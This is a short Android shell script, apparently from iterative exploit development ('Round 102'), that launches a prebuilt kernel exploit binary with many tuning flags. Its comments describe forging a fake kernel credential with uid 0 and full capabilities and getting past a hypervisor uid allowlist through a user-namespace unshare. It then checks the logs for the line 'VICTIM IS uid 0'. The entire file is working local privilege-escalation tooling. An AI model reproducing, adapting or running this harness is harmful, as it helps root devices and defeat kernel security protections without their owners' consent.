#!/system/bin/sh
# Round 102: hand-built fake cred in the payload page (GLK_CRED_FAKE=78):
# uid 0, gid/egid/sgid/fsgid = 2000, full caps, security blob SID 1,
# user_ns = init_user_ns, group_info = init_groups.  The HKIP uid allowlist bit
# is lit by unshare(CLONE_NEWUSER) inside the victim.
BIN=/data/local/tmp/glkMR
LOG=/data/local/tmp/l5_r105.log
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_L5_ATTEMPTS=3
export GLK_CRED_FAKE=78
export GLK_FAKE_GID=2000
export GLK_CRED_PAGE_OFF=1080
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_NO_TIF_FIX=1
# TIF fix off: the sched_yield inside it is a syscall right before the carrier
# and shifts the fd_set copy geometry.
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
{
echo "=== round102 ==="
grep -a "fake cred" $LOG | tail -2
grep -a "L5 unshare:" $LOG
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG
} >> /data/local/tmp/verdicts.txt 2>&1